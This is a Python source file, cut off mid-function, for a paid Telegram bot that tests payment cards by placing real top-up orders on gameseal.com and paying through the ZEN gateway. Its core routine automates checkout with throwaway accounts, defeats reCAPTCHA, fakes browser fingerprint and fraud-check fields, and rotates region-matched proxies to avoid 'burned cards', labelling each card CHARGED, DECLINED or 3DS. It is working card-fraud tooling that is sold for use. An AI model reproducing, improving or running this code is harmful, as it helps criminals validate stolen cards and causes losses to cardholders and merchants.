#!/usr/bin/env python3
"""
GameSeal Telegram Bot v5 — Full Proxy Management + Dashboard
==============================================================

Implements:
  • /sc (single check) — replaced /chk
  • /proxycheck — test all proxies, report alive/dead, auto-remove dead
  • Dead proxy auto-ejection — 3 consecutive failures → removed
  • Proxy tags / groups — tag by region/type, route cards based on BIN
  • BIN-based proxy routing — US cards → US proxies, etc.
  • /proxycount — live proxy stats + per-proxy success tracking
  • Web dashboard — HTML status page (port 8080)
  • Concurrent user limit — max simultaneous mass checks
  • Per-proxy success stats — charged/declined/errors tracked per proxy
"""

import asyncio
import base64
import csv
import html
import io
import json
import logging
import os
import random
import re
import secrets
import string
import threading
import time
import uuid
from concurrent.futures import ThreadPoolExecutor, as_completed
from datetime import datetime, timedelta
from http.server import HTTPServer, BaseHTTPRequestHandler
from pathlib import Path
from urllib.parse import urljoin

import requests
from telegram import Update
from telegram.constants import ParseMode
from telegram.ext import (
    Application,
    CommandHandler,
    ConversationHandler,
    MessageHandler,
    filters,
    ContextTypes,
)

logging.basicConfig(format="%(asctime)s - %(name)s - %(levelname)s - %(message)s", level=logging.INFO)
logger = logging.getLogger(__name__)

# ═══════════════════════════════════════════════════════════════════════════════
# CONFIG
# ═══════════════════════════════════════════════════════════════════════════════

# ── Railway / Environment config ──────────────────────────────────
# All settings can be set via environment variables (with _ instead of dots).
# On Railway, set these in the dashboard under Variables.

BOT_TOKEN = os.environ.get("BOT_TOKEN", "YOUR_BOT_TOKEN_HERE")

_raw_admins = os.environ.get("ADMIN_IDS", "123456789")
ADMIN_IDS = [int(x.strip()) for x in _raw_admins.split(",") if x.strip().isdigit()]

RETRY_MAX = int(os.environ.get("RETRY_MAX", "2"))
RETRY_DELAY = float(os.environ.get("RETRY_DELAY", "1.5"))
WAVE_SIZE = int(os.environ.get("WAVE_SIZE", "3"))
WAVE_DELAY = float(os.environ.get("WAVE_DELAY", "2.0"))
MAX_WORKERS = int(os.environ.get("MAX_WORKERS", "5"))
RATE_LIMIT_CARDS_MIN = int(os.environ.get("RATE_LIMIT_CARDS_MIN", "0"))

PROXY_CHECK_TIMEOUT = int(os.environ.get("PROXY_CHECK_TIMEOUT", "10"))
PROXY_MAX_FAIL = int(os.environ.get("PROXY_MAX_FAIL", "3"))
MAX_CONCURRENT_USERS = int(os.environ.get("MAX_CONCURRENT_USERS", "3"))

# Dashboard — Railway injects $PORT; use it if available, else default
DASHBOARD_PORT = int(os.environ.get("DASHBOARD_PORT", os.environ.get("PORT", "8080")))
DASHBOARD_HOST = os.environ.get("DASHBOARD_HOST", "0.0.0.0")

CONTACT = os.environ.get("CONTACT", "@Poriot_ke")

DATA_DIR = Path("data")
DATA_DIR.mkdir(exist_ok=True)
RESULTS_DIR = DATA_DIR / "results"
RESULTS_DIR.mkdir(exist_ok=True)
ACCESS_FILE = DATA_DIR / "access.json"
KEYS_FILE = DATA_DIR / "keys.json"
PROXIES_FILE = DATA_DIR / "proxies.json"

# ── GameSeal constants ──────────────────────────────────────────────
BASE = "https://gameseal.com"
PRODUCT_SLUG = "pubg-mobile-60-uc-unknown-cash-direct-top-up-global"
PRODUCT_ID = "019bd77df6647139b46f487ba5a59509"
DEFAULT_PUBG_ID = "51458699098"
ADDRESS = {"street": "-Not-specified-", "postal_code": "00-000", "city": "-Not-specified-",
           "country_id": "a9ad9f2a583b4e258d911f0164109fef"}
SALUTATION_ID = "cff3f5378c004217b7924137dc4d2789"
PAYMENT_METHOD_ID = "018e80175b3c7345b87e04248d87c021"
FIELDSET_ID = "019bea273e3172e99f8de1bfb2a99c29"
RECAPTCHA_SITEKEY = "6Ldp1ckkAAAAAFO5g616r_vvFaihGgKkWut3cBli"
RECAPTCHA_CO = "aHR0cHM6Ly9nYW1lc2VhbC5jb206NDQz"

# ═══════════════════════════════════════════════════════════════════════════════
# JSON HELPERS
# ═══════════════════════════════════════════════════════════════════════════════

def _load_json(path: Path) -> dict:
    if path.exists():
        try:
            with open(path) as f:
                return json.load(f)
        except (json.JSONDecodeError, OSError):
            return {}
    return {}

def _save_json(path: Path, data: dict):
    with open(path, "w") as f:
        json.dump(data, f, indent=2, default=str)

# ═══════════════════════════════════════════════════════════════════════════════
# PROXY SYSTEM v2 — with tags, stats, health
# ═══════════════════════════════════════════════════════════════════════════════

RE_URI = re.compile(
    r'^(?:(?P<scheme>https?|socks4[ah]?|socks5[ah]?)://)?'
    r'(?:(?P<user>[^:@\s]+):(?P<pass>[^@\s]+)@)?'
    r'(?P<host>(?:\[[\da-f:]+\]|[\w.-]+))'
    r':(?P<port>\d+)'
    r'(?::(?P<user2>[^:@\s]+):(?P<pass2>[^\s]+))?$',
    re.IGNORECASE,
)

def normalize_proxy(raw: str) -> str | None:
    raw = raw.strip()
    if not raw or raw.startswith("#") or raw.startswith("//"):
        return None
    # Strip tags (suffix after | or after space)
    raw_clean = re.split(r'\s+', raw)[0]
    m = RE_URI.match(raw_clean)
    if not m:
        return None
    scheme = (m.group("scheme") or "http").lower()
    host = m.group("host")
    port = m.group("port")
    user = m.group("user") or m.group("user2")
    pw = m.group("pass") or m.group("pass2")
    if scheme.startswith("socks4"):
        scheme = "socks4"
    elif scheme.startswith("socks5"):
        scheme = "socks5"
    elif scheme not in ("http", "https"):
        scheme = "http"
    try:
        if int(port) < 1 or int(port) > 65535:
            return None
    except ValueError:
        return None
    return f"{scheme}://{user}:{pw}@{host}:{port}" if user and pw else f"{scheme}://{host}:{port}"

def parse_tags(raw: str) -> list[str]:
    """Extract tags from a proxy input line: 'proxy_url US,RESIDENTIAL'"""
    rest = raw.strip()
    # Remove the proxy URL part (first token)
    parts = rest.split(None, 1)
    if len(parts) < 2:
        return []
    tag_str = parts[1].strip().strip("|").strip()
    return [t.strip().upper() for t in tag_str.replace(",", " ").split() if t.strip()]

def load_proxies() -> list[dict]:
    """Return list of proxy dicts, auto-migrating old string format."""
    data = _load_json(PROXIES_FILE)
    raw = data.get("proxies", [])
    if raw and isinstance(raw[0], str):
        migrated = []
        for url in raw:
            migrated.append({
                "url": url, "tags": [], "alive": True,
                "fail_count": 0, "total_uses": 0,
                "charged_count": 0, "declined_count": 0,
                "error_count": 0, "last_used": None, "last_checked": None,
            })
        save_proxies(migrated)
        return migrated
    return raw

def save_proxies(proxies: list[dict]):
    _save_json(PROXIES_FILE, {"proxies": proxies, "count": len(proxies)})

def add_proxies(lines: list[str]) -> tuple[int, int, int]:
    """Add proxies with optional tags. Returns (added, invalid, tag_count)."""
    existing_urls = {p["url"] for p in load_proxies()}
    to_add = []
    invalid = 0
    tag_count = 0
    for raw in lines:
        url = normalize_proxy(raw)
        if not url:
            invalid += 1
            continue
        if url in existing_urls:
            continue
        tags = parse_tags(raw)
        if tags:
            tag_count += 1
        to_add.append({
            "url": url, "tags": tags, "alive": True,
            "fail_count": 0, "total_uses": 0,
            "charged_count": 0, "declined_count": 0,
            "error_count": 0, "last_used": None, "last_checked": None,
        })
        existing_urls.add(url)
    all_proxies = load_proxies() + to_add
    save_proxies(all_proxies)
    return len(to_add), invalid, tag_count

def proxy_count() -> int:
    return len(load_proxies())

def alive_count() -> int:
    return sum(1 for p in load_proxies() if p.get("alive", True))

def get_random_proxy(bin_prefix: str | None = None) -> dict | None:
    """Pick a proxy, optionally preferring region-matched proxies by BIN."""
    proxies = [p for p in load_proxies() if p.get("alive", True)]
    if not proxies:
        return None
    # BIN-based routing
    if bin_prefix and len(bin_prefix) >= 1:
        target_tags = _bin_to_tags(bin_prefix)
        if target_tags:
            matched = [p for p in proxies if any(t in p.get("tags", []) for t in target_tags)]
            if matched:
                return random.choice(matched)
    return random.choice(proxies)

def _bin_to_tags(bin_prefix: str) -> list[str]:
    """Rough BIN-to-region mapping."""
    first = bin_prefix[0]
    if first == "4":    # Visa — mostly US, some EU
        return ["US"]
    elif first == "5":   # MC — US + international
        return ["US"]
    elif first == "3":   # Amex/JCB — varies
        return ["US", "EU"]
    elif first == "6":   # Discover — mostly US
        return ["US"]
    return []

def record_proxy_use(url: str, status: str):
    """Update per-proxy stats after a check completes."""
    proxies = load_proxies()
    for p in proxies:
        if p["url"] == url:
            p["total_uses"] = p.get("total_uses", 0) + 1
            p["last_used"] = datetime.now().isoformat()
            if status == "CHARGED":
                p["charged_count"] = p.get("charged_count", 0) + 1
                p["fail_count"] = 0  # reset fail streak on success
            elif status == "DECLINED":
                p["declined_count"] = p.get("declined_count", 0) + 1
                p["fail_count"] = 0
            elif status == "3DS":
                p["declined_count"] = p.get("declined_count", 0) + 1
                p["fail_count"] = 0
            else:
                p["error_count"] = p.get("error_count", 0) + 1
                p["fail_count"] = p.get("fail_count", 0) + 1
                # Auto-eject if fail streak exceeds limit
                if p["fail_count"] >= PROXY_MAX_FAIL:
                    p["alive"] = False
                    logger.warning(f"Proxy auto-ejected: {url} ({p['fail_count']} failures)")
            break
    save_proxies(proxies)

def mark_proxy_alive(url: str, alive: bool):
    proxies = load_proxies()
    for p in proxies:
        if p["url"] == url:
            p["alive"] = alive
            p["last_checked"] = datetime.now().isoformat()
            if alive:
                p["fail_count"] = 0
            break
    save_proxies(proxies)

def clear_proxies():
    save_proxies([])


# ── Proxy tester ────────────────────────────────────────────────────

def test_single_proxy(proxy_url: str) -> bool:
    """Test if a proxy is working by hitting httpbin.org/ip."""
    try:
        proxies = {"http": proxy_url, "https": proxy_url}
        resp = requests.get("https://httpbin.org/ip", proxies=proxies,
                            timeout=PROXY_CHECK_TIMEOUT)
        return resp.status_code == 200
    except Exception:
        return False

# ═══════════════════════════════════════════════════════════════════════════════
# PLAYER ID SYSTEM — per-user PUBG ID, persisted
# ═══════════════════════════════════════════════════════════════════════════════

PLAYER_IDS_FILE = DATA_DIR / "player_ids.json"

def load_player_ids() -> dict[str, str]:
    """Return {user_id_str: player_id_str}"""
    return _load_json(PLAYER_IDS_FILE)

def save_player_ids(data: dict):
    _save_json(PLAYER_IDS_FILE, data)

def get_player_id(uid: int) -> str:
    """Get a user's custom PUBG ID, or the default."""
    data = load_player_ids()
    return data.get(str(uid), DEFAULT_PUBG_ID)

def set_player_id(uid: int, player_id: str):
    """Set a user's custom PUBG ID."""
    data = load_player_ids()
    data[str(uid)] = player_id.strip()
    save_player_ids(data)

def reset_player_id(uid: int):
    """Remove custom override, reverting to default."""
    data = load_player_ids()
    data.pop(str(uid), None)
    save_player_ids(data)

# ═══════════════════════════════════════════════════════════════════════════════
# ACCESS SYSTEM
# ═══════════════════════════════════════════════════════════════════════════════

def load_access() -> dict:
    return _load_json(ACCESS_FILE)

def save_access(access: dict):
    _save_json(ACCESS_FILE, access)

def user_has_access(uid: int) -> bool:
    access = load_access()
    entry = access.get(str(uid))
    if not entry:
        return False
    try:
        return datetime.now() < datetime.fromisoformat(entry["expires"])
    except (ValueError, KeyError):
        return False

def grant_access(uid: int, days: int, added_by="admin") -> datetime:
    access = load_access()
    expiry = datetime.now() + timedelta(days=days)
    access[str(uid)] = {"expires": expiry.isoformat(), "added_by": str(added_by)}
    save_access(access)
    return expiry

def access_remaining(uid: int) -> str:
    access = load_access()
    entry = access.get(str(uid))
    if not entry:
        return ""
    try:
        expiry = datetime.fromisoformat(entry["expires"])
        now = datetime.now()
        if now >= expiry:
            return ""
        delta = expiry - now
        parts = []
        if delta.days:
            parts.append(f"{delta.days}d")
        if delta.seconds // 3600:
            parts.append(f"{delta.seconds // 3600}h")
        parts.append(f"{delta.seconds % 3600 // 60}m")
        return " ".join(parts)
    except (ValueError, KeyError):
        return ""

def load_keys() -> dict:
    return _load_json(KEYS_FILE)

def save_keys(keys: dict):
    _save_json(KEYS_FILE, keys)

def generate_key(days: int) -> str:
    keys = load_keys()
    while True:
        p = lambda: secrets.token_hex(4).upper()
        key = f"GS-{p()}-{p()}-{p()}"
        if key not in keys:
            break
    keys[key] = {"days": days, "created": datetime.now().isoformat(), "redeemed_by": None}
    save_keys(keys)
    return key

def redeem_key(key: str, uid: int):
    keys = load_keys()
    key = key.strip().upper()
    entry = keys.get(key)
    if not entry:
        return False, "❌ Invalid key."
    if entry["redeemed_by"]:
        return False, "❌ Key already used."
    expiry = grant_access(uid, entry["days"], added_by="key")
    entry["redeemed_by"] = str(uid)
    save_keys(keys)
    return True, f"✅ Access until {expiry.strftime('%Y-%m-%d %H:%M UTC')}"

# ═══════════════════════════════════════════════════════════════════════════════
# ACCESS + PROXY GATES
# ═══════════════════════════════════════════════════════════════════════════════

NO_PROXY_WARN = (
    "⚠️ *No Proxies Loaded*\n\n"
    "Running without proxies → burned cards.\n"
    "Use `/addproxy` to add proxies.\n\n"
    "• Paste or upload `.txt`\n"
    "• Reply to a proxy list with `/addproxy`\n"
    "• Format: `http://user:pass@ip:port` or `socks5://ip:port`\n"
    "• Tags: `proxy_url US,RESIDENTIAL`"
)

ACCESS_DENIED = f"🔒 *No Access*\n\nContact {CONTACT} to purchase access."

def proxy_guard(func):
    async def wrapper(update, context):
        if proxy_count() == 0:
            await update.message.reply_text(NO_PROXY_WARN, parse_mode=ParseMode.MARKDOWN)
            return ConversationHandler.END
        return await func(update, context)
    return wrapper

def require_access(func):
    async def wrapper(update, context):
        uid = update.effective_user.id
        if uid in ADMIN_IDS or user_has_access(uid):
            return await func(update, context)
        await update.message.reply_text(ACCESS_DENIED, parse_mode=ParseMode.MARKDOWN)
        return ConversationHandler.END
    return wrapper

# ── Concurrent user limiter ─────────────────────────────────────────

_active_sessions: set[int] = set()
_session_lock = threading.Lock()

def acquire_session(uid: int) -> bool:
    with _session_lock:
        if len(_active_sessions) >= MAX_CONCURRENT_USERS and uid not in _active_sessions:
            return False
        _active_sessions.add(uid)
        return True

def release_session(uid: int):
    with _session_lock:
        _active_sessions.discard(uid)

def session_guard(func):
    async def wrapper(update, context):
        uid = update.effective_user.id
        if not acquire_session(uid):
            active = ", ".join(str(u) for u in list(_active_sessions)[:5])
            await update.message.reply_text(
                f"⏳ *Concurrent limit reached* ({MAX_CONCURRENT_USERS}).\n"
                f"Currently active: `{active}`\n"
                "Wait for a slot or ask an admin.",
                parse_mode=ParseMode.MARKDOWN,
            )
            return ConversationHandler.END
        try:
            return await func(update, context)
        finally:
            release_session(uid)
    return wrapper

# ═══════════════════════════════════════════════════════════════════════════════
# CARD VALIDATION
# ═══════════════════════════════════════════════════════════════════════════════

def luhn_check(cc: str) -> bool:
    digits = [int(d) for d in cc if d.isdigit()]
    if len(digits) < 13 or len(digits) > 19:
        return False
    s = 0
    for i, d in enumerate(reversed(digits)):
        if i % 2 == 0:
            s += d
        else:
            x = d * 2
            s += x if x < 10 else x - 9
    return s % 10 == 0

def validate_card(raw: str) -> dict | None:
    raw = raw.strip()
    parts = raw.split("|") if "|" in raw else raw.split()
    if len(parts) != 4:
        return None
    num, month, year, cvv = [p.strip() for p in parts]
    if not num.isdigit() or not (13 <= len(num) <= 19) or not luhn_check(num):
        return None
    month = month.zfill(2)
    if not month.isdigit() or not (1 <= int(month) <= 12):
        return None
    if len(year) == 2:
        year = "20" + year
    if not year.isdigit() or len(year) != 4:
        return None
    now = datetime.now()
    if int(year) < now.year or (int(year) == now.year and int(month) < now.month):
        return None
    if not cvv.strip().isdigit() or len(cvv.strip()) not in (3, 4):
        return None
    return {"number": num, "month": month, "year": year, "cvv": cvv.strip()}

def card_brand(num: str) -> str:
    f = num[0]
    if f == "4": return "Visa"
    if f == "5": return "MasterCard"
    if f == "3": return "Amex" if num[1] in ("4", "7") else "JCB"
    if f == "6": return "Discover"
    return "Unknown"

def mask_card(num: str) -> str:
    return f"{num[:6]}******{num[-4:]}"

# ═══════════════════════════════════════════════════════════════════════════════
# CORE CHECK
# ═══════════════════════════════════════════════════════════════════════════════

def rand_email():
    return f"{''.join(random.choices(string.ascii_lowercase, k=8))}{random.randint(100,9999)}@gmail.com"

def extract_csrf(html):
    for p in [
        r'name="csrf[_-]token"\s+(?:content|value)="([^"]+)"',
        r'value="([^"]+)"\s+name="csrf[_-]token"',
        r'name="_csrf_token"\s+(?:content|value)="([^"]+)"',
        r'"csrfToken":\s*"([^"]+)"',
    ]:
        m = re.search(p, html, re.IGNORECASE)
        if m:
            return m.group(1)
    return None

def get_recaptcha(session):
    r = session.get(f"https://www.recaptcha.net/recaptcha/api.js?render={RECAPTCHA_SITEKEY}",
                    headers={"Referer": f"{BASE}/"})
    vm = re.search(r"releases/([^/]+)/recaptcha", r.text)
    if not vm:
        return None
    v = vm.group(1)
    au = f"https://www.recaptcha.net/recaptcha/api2/anchor?ar=1&k={RECAPTCHA_SITEKEY}&co={RECAPTCHA_CO}&hl=en&v={v}&size=invisible"
    r = session.get(au, headers={"Referer": f"{BASE}/"})
    m = re.search(r'id="recaptcha-token"\s+value="([^"]+)"', r.text)
    if not m:
        return None
    r = session.post(f"https://www.recaptcha.net/recaptcha/api2/reload?k={RECAPTCHA_SITEKEY}",
                     data={"v": v, "reason": "q", "c": m.group(1), "k": RECAPTCHA_SITEKEY,
                           "co": RECAPTCHA_CO, "hl": "en", "size": "invisible",
                           "chr": "%5B89%2C64%2C27%5D", "vh": "13599012192", "bg": ""},
                     headers={"Content-Type": "application/x-www-form-urlencoded", "Referer": au})
    rr = re.search(r'\["rresp","([^"]+)"', r.text)
    return rr.group(1) if rr else None

def _session(proxy: str) -> requests.Session:
    s = requests.Session()
    s.headers.update({"User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/148.0.0.0 Safari/537.36",
                      "Accept-Language": "en-US,en;q=0.9", "Accept-Encoding": "gzip, deflate, br, zstd",
                      "sec-ch-ua": '"Chromium";v="148", "Google Chrome";v="148", "Not/A)Brand";v="99"',
                      "sec-ch-ua-mobile": "?0", "sec-ch-ua-platform": '"Windows"'})
    s.proxies = {"http": proxy, "https": proxy}
    return s

def check_card(card: dict, proxy: str, player_id: str = DEFAULT_PUBG_ID) -> dict:
    s = _session(proxy)
    cc = card["number"]; exp = f"{card['month'].zfill(2)}{card['year'][-2:]}"
    cf = f"{cc}|{card['month']}|{card['year']}|{card['cvv']}"
    em = rand_email()
    hh = {"Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
          "Sec-Fetch-Dest": "document", "Sec-Fetch-Mode": "navigate",
          "Sec-Fetch-Site": "same-origin", "Upgrade-Insecure-Requests": "1"}
    try:
        s.get(f"{BASE}/", headers={**hh, "Sec-Fetch-Site": "none"}, timeout=30)
        s.get(f"{BASE}/{PRODUCT_SLUG}", headers={**hh, "Referer": f"{BASE}/"}, timeout=30)
        s.post(f"{BASE}/topups/validate-fields", headers={"Accept":"application/json","Content-Type":"application/json","Origin":BASE,"Referer":f"{BASE}/{PRODUCT_SLUG}"},
               json={"productId": PRODUCT_ID, "fields": {"playerid": player_id}}, timeout=15)
        boundary = f"----WebKitFormBoundary{''.join(random.choices(string.ascii_letters+string.digits,k=16))}"
        pj = json.dumps({"topupFields":{"playerid":{"label":"Player ID","value":player_id,"displayLabel":player_id}},"fieldsetId":FIELDSET_ID})
        pid = PRODUCT_ID
        mp = [f'--{boundary}\r\nContent-Disposition: form-data; name="lineItems[{pid}][quantity]"\r\n\r\n1',
              f'--{boundary}\r\nContent-Disposition: form-data; name="redirectTo"\r\n\r\nfrontend.checkout.cart.page',
              f'--{boundary}\r\nContent-Disposition: form-data; name="redirectUrl"\r\n\r\n/checkout/cart',
              f'--{boundary}\r\nContent-Disposition: form-data; name="lineItems[{pid}][id]"\r\n\r\n{pid}',
              f'--{boundary}\r\nContent-Disposition: form-data; name="lineItems[{pid}][type]"\r\n\r\nproduct',
              f'--{boundary}\r\nContent-Disposition: form-data; name="lineItems[{pid}][referencedId]"\r\n\r\n{pid}',
              f'--{boundary}\r\nContent-Disposition: form-data; name="lineItems[{pid}][stackable]"\r\n\r\n1',
              f'--{boundary}\r\nContent-Disposition: form-data; name="lineItems[{pid}][removable]"\r\n\r\n1',
              f'--{boundary}\r\nContent-Disposition: form-data; name="platform-name"\r\n\r\nPUBG mobile',
              f'--{boundary}\r\nContent-Disposition: form-data; name="type-name"\r\n\r\nDirect Top-Up',
              f'--{boundary}\r\nContent-Disposition: form-data; name="product-name"\r\n\r\nPUBG Mobile 60 UC (Unknown Cash) Direct Top-Up - GLOBAL',
              f'--{boundary}\r\nContent-Disposition: form-data; name="brand-name"\r\n\r\nPUBG Mobile',
              f'--{boundary}\r\nContent-Disposition: form-data; name="dtgs-gtm-currency-code"\r\n\r\nEUR',
              f'--{boundary}\r\nContent-Disposition: form-data; name="dtgs-gtm-product-price"\r\n\r\n0.82',
              f'--{boundary}\r\nContent-Disposition: form-data; name="dtgs-gtm-product-sku"\r\n\r\nSW98189',
              f'--{boundary}\r\nContent-Disposition: form-data; name="atc_placement"\r\n\r\npdp-buynow',
              f'--{boundary}\r\nContent-Disposition: form-data; name="lineItems[{pid}][payload]"\r\n\r\n{pj}']
        body = "\r\n".join(mp) + f"\r\n--{boundary}--\r\n"
        s.post(f"{BASE}/checkout/line-item/add",headers={"Content-Type":f"multipart/form-data; boundary={boundary}","Origin":BASE,"Referer":f"{BASE}/{PRODUCT_SLUG}"},data=body.encode(),allow_redirects=True,timeout=15)
        s.get(f"{BASE}/checkout/cart",headers={**hh,"Referer":f"{BASE}/{PRODUCT_SLUG}"},timeout=15)
        tok = get_recaptcha(s)
        reg = {"redirectTo":"frontend.checkout.confirm.page","redirectParameters":"","errorRoute":"frontend.checkout.cart.page","errorParameters":"","email":em,"createCustomerAccount":"0","acceptedDataProtection":"1","salutationId":SALUTATION_ID,"firstName":"-Not-specified-","lastName":"-Not-specified-","billingAddress[street]":ADDRESS["street"],"billingAddress[zipcode]":ADDRESS["postal_code"],"billingAddress[city]":ADDRESS["city"],"billingAddress[countryId]":ADDRESS["country_id"]}
        if tok: reg["_grecaptcha_v3"] = tok
        r = s.post(f"{BASE}/account/register",headers={"Content-Type":"application/x-www-form-urlencoded","Origin":BASE,"Referer":f"{BASE}/checkout/cart"},data=reg,allow_redirects=True,timeout=15)
        if r.status_code==403 or "/checkout/cart" in r.url:
            return {"card":cf,"gate":"GameSeal","status":"ERROR","message":"Reg blocked"}
        if "/checkout/confirm" not in r.url:
            s.get(f"{BASE}/checkout/confirm",headers={**hh,"Referer":f"{BASE}/account/register"},timeout=15)
        s.post(f"{BASE}/checkout/configure",headers={"Content-Type":"application/x-www-form-urlencoded","Origin":BASE,"Referer":f"{BASE}/checkout/confirm"},data={"redirectTo":"frontend.checkout.confirm.page","redirectParameters":'{"redirected":0}',"countryGroup":ADDRESS["country_id"],"paymentMethodId":PAYMENT_METHOD_ID},allow_redirects=True,timeout=15)
        r = s.post(f"{BASE}/checkout/order",headers={"Content-Type":"application/x-www-form-urlencoded","Origin":BASE,"Referer":f"{BASE}/account/order","Cache-Control":"max-age=0"},data={"gs-street":ADDRESS["street"],"gs-postal-code":ADDRESS["postal_code"],"gs-city":ADDRESS["city"],"gs-country":ADDRESS["country_id"],"tos":"true","GsNethoneSessionIdentifier":uuid.uuid4().hex},allow_redirects=False,timeout=15)
        zu = None
        if r.status_code in (301,302,303):
            zu = r.headers.get("Location","")
            if not zu.startswith("http"): zu = urljoin(BASE,zu)
        if not zu or "zen.com" not in zu:
            return {"card":cf,"gate":"GameSeal","status":"ERROR","message":"No ZEN redirect"}
        cid = zu.rstrip("/").split("/")[-1].split("?")[0]
        ZEN = "https://secure.zen.com"
        zh = {"Accept":"application/json","Referer":f"{ZEN}/{cid}","Origin":ZEN,"Sec-Fetch-Dest":"empty","Sec-Fetch-Mode":"cors","Sec-Fetch-Site":"same-origin"}
        s.get(zu,headers={"Accept":"text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8","Referer":f"{BASE}/checkout/order"},timeout=15)
        s.get(f"{ZEN}/api/checkouts/{cid}/status",headers=zh,timeout=15)
        rc = s.get(f"{ZEN}/api/v2/checkouts/{cid}",headers=zh,timeout=15)
        cd = rc.json() if rc.status_code==200 else {}
        amt = cd.get("amount","0.82"); cur = cd.get("currency","EUR")
        ps = f"{amt} {cur}"
        chan = "COR_MASTERCARD" if cc[0]=="5" else "COR_VISA"
        rpm = s.get(f"{ZEN}/api/v1/checkouts/{cid}/available-payment-methods",headers=zh,params={"country":"PK","offset":0,"limit":50},timeout=15)
        tid = None
        def ft(obj):
            if isinstance(obj,dict):
                if "termsId" in obj and obj["termsId"]: return obj["termsId"]
                for v in obj.values():
                    r=ft(v)
                    if r: return r
            elif isinstance(obj,list):
                for i in obj:
                    r=ft(i)
                    if r: return r
            return None
        if rpm.status_code==200: tid=ft(rpm.json())
        if not tid: tid=ft(cd)
        if not tid:
            r2=s.get(zu,headers={"Accept":"text/html","Referer":f"{BASE}/"},timeout=15)
            tm=re.search(r'termsId["\s:]+(["\'])([a-f0-9-]{36})\1',r2.text)
            if tm: tid=tm.group(2)
        if not tid: tid="fafb2ee2-93ba-496b-b3c3-ec1794a41fbe"
        s.post(f"{ZEN}/api/checkouts/{cid}/acquire-card-currency",headers={**zh,"Content-Type":"application/json"},json={"cardNumber":cc},timeout=15)
        tms=str(uuid.uuid4())
        fp=json.dumps({"version":"1.4.1","metadata":{},"data":[{"name":"THREATMETRIX","value":tms}]})
        pl={"channelCode":"PCL_CARD","fraudFields":{"browserData":{"availableScreenResolution":[1536,816],"colorDepth":32,"javaEnabled":False,"language":"en-US","screenResolution":[1536,864],"timezone":"Asia/Karachi","timezoneOffset":-300,"userAgent":s.headers["User-Agent"]},"fingerPrintId":"ZEN;"+base64.b64encode(fp.encode()).decode()},"cardPayment":{"cvv":card["cvv"],"number":cc,"expirationDate":exp},"aft":False,"channelVariant":chan}
        if tid: pl["termsId"]=tid
        r=s.post(f"{ZEN}/api/checkouts/{cid}/payments",headers={**zh,"Content-Type":"application/json"},json=pl,timeout=30)

        if r.status_code in (200,201):
            res=r.json(); st=res.get("status","UNKNOWN").upper(); txn=res.get("id",res.get("transactionId",""))
            if st=="PAYMENT_STARTED" and txn:
                time.sleep(2)
                s.get(f"{ZEN}/api/checkouts/{cid}/status",headers=zh,timeout=15)
                sr=s.get(f"{ZEN}/api/checkouts/{cid}/summary",headers=zh,timeout=15)
                smr=sr.json() if sr.status_code==200 else {}
                def h3(o):
                    sj=json.dumps(o) if isinstance(o,(dict,list)) else str(o)
                    return "cardauth" in sj or "threeds" in sj.lower() or "3ds" in sj.lower()
                if h3(smr): st="3DS"
                else:
                    s.patch(f"{ZEN}/api/checkouts/{cid}/payments/{txn}/redirect",headers={**zh,"Content-Type":"application/json"},json={},timeout=15)
                    for _ in range(10):
                        time.sleep(2)
                        sr=s.get(f"{ZEN}/api/checkouts/{cid}/status",headers=zh,timeout=15)
                        if sr.status_code==200:
                            ns=sr.json().get("status","")
                            if ns=="PAYMENT_REJECTED": st="DECLINED"; break
                            if ns=="PAYMENT_ACCEPTED": st="CHARGED"; break
                            if ns not in ("","PAYMENT_STARTED"): st=ns; break
                        sm=s.get(f"{ZEN}/api/checkouts/{cid}/summary",headers=zh,timeout=15)
                        if sm.status_code==200 and h3(sm.json()): st="3DS"; break
            m={"PAYMENT_ACCEPTED":"CHARGED","CHARGED":"CHARGED","PAYMENT_REJECTED":"DECLINED","DECLINED":"DECLINED","3DS":"3DS","PAYMENT_STARTED":"PENDING"}
            return {"card":cf,"gate":"GameSeal","price":ps,"status":m.get(st,st)}
        elif r.status_code in (400,422):
            err=r.json(); el=err.get("error",{}).get("errors",[]); msg=el[0].get("message","") if el else err.get("error",{}).get("message","")
            return {"card":cf,"gate":"GameSeal","price":ps,"status":"DECLINED","message":msg}
        else:
            return {"card":cf,"gate":"GameSeal","price":ps,"status":"ERROR","message":f"HTTP {r.status_code}"}
    except requests.Timeout: return {"card":cf,"gate":"GameSeal","status":"ERROR","message":"Timeout"}
    except requests.ConnectionError: return {"card":cf,"gate":"GameSeal","status":"ERROR","message":"Connection error"}
    except Exception as e: return {"card":cf,"gate":"GameSeal","status":"ERROR","message":str(e)[:80]}

def _transient(r: dict) -> bool:
    if r["status"] in ("CHARGED","DECLINED","3DS","PENDING"): return False
    m=r.get("message","")
    return any(p.lower() in m.lower() for p in ["HTTP 5","No ZEN","Connection","Timeout","Reg blocked","timeout","connection"])

def check_card_with_retry(card: dict, attempt: int = 0, player_id: str = DEFAULT_PUBG_ID) -> dict:
    proxy = get_random_proxy(card["number"])
    if not proxy:
        return {"card":"?","gate":"GameSeal","status":"ERROR","message":"No proxies"}
    url = proxy["url"]
    result = check_card(card, proxy=url, player_id=player_id)
    result["_proxy"] = url
    record_proxy_use(url, result["status"])
    if _transient(result) and attempt < RETRY_MAX:
        logger.info(f"Retry {attempt+1}/{RETRY_MAX} for {card['number'][-4:]} — {result.get('message','')}")
        time.sleep(RETRY_DELAY)
        return check_card_with_retry(card, attempt + 1, player_id)
    return result

# ═══════════════════════════════════════════════════════════════════════════════
# FORMATTING
# ═══════════════════════════════════════════════════════════════════════════════

SE = {"CHARGED":"✅","DECLINED":"❌","3DS":"🛡️","PENDING":"⏳","ERROR":"⚠️"}

def fmt_detailed(r: dict) -> str:
    st = r.get("status","UNKNOWN"); em = SE.get(st,"❓")
    raw = r.get("card","???"); parts = raw.split("|")
    mk = mask_card(parts[0]) if parts else raw; br = card_brand(parts[0]) if parts else "?"
    lines = [f"{em} *{st}*", f"┣ Card: `{mk}`", f"┣ Brand: {br}", f"┣ Gateway: {r.get('gate','?')}"]
    if r.get("price"): lines.append(f"┣ Price: {r['price']}")
    if r.get("message"): lines.append(f"┣ Message: `{r['message']}`")
    if r.get("_proxy"): lines.append(f"┗ Proxy: `{r['_proxy'].split('@')[-1].split(':')[0]}`")
    else: lines.append(f"┗ BIN: `{parts[0][:6] if parts else '?'}`")
    return "\n".join(lines)

def fmt_compact(r: dict) -> str:
